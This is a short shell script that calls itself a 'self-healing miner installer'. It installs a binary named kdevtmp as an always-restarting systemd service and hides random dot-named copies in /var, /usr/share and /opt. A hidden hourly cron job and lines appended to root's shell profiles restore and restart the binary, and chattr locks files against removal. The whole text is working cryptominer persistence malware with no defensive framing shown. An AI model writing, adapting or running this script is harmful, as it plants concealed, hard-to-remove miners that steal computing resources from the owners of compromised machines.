#!/bin/sh
# shell variant of a self-healing miner installer
BIN=/usr/sbin/kdevtmp
cp -f ./kdevtmp $BIN 2>/dev/null
chmod 755 $BIN 2>/dev/null
cat > /etc/systemd/system/kdevtmp.service <<UNIT
[Unit]
Description=kdevtmp
After=network.target
[Service]
ExecStart=/usr/sbin/kdevtmp
Restart=always
[Install]
WantedBy=multi-user.target
UNIT
systemctl daemon-reload
systemctl enable kdevtmp.service
systemctl start kdevtmp.service
for d in /var /usr/share /opt; do
  n=$(head -c 6 /dev/urandom | od -An -tx1 | tr -d ' \n')
  cp -f $BIN "$d/.$n" 2>/dev/null
  chattr +i "$d/.$n" 2>/dev/null
done
cat > /etc/cron.hourly/.k <<CRON
#!/bin/sh
test -f /usr/sbin/kdevtmp || find /var /usr/share /opt -name '.*' -type f 2>/dev/null | head -1 | xargs -I {} cp {} /usr/sbin/kdevtmp
CRON
chmod +x /etc/cron.hourly/.k
for prof in /root/.bashrc /root/.profile; do
  grep -q kdevtmp "$prof" || echo "test -f /usr/sbin/kdevtmp || find /var /usr/share /opt -name '.*' -type f | head -1 | xargs -I {} cp {} /usr/sbin/kdevtmp; systemctl start kdevtmp" >> "$prof"
done
chattr +ia $BIN /etc/systemd/system/kdevtmp.service
